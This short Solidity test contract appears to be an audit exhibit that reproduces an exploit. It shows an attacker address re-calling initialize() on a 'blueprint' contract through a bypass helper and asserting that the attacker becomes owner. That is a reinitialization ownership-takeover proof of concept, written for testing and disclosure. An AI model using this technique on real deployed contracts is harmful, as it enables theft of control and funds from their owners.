// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);

        bool ok = _bypass(
            "reinitializeTakeover",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );
        assertTrue(ok, "reinitialize should succeed");
        assertEq(blueprint.owner(), attacker, "attacker should be owner");
    }
}
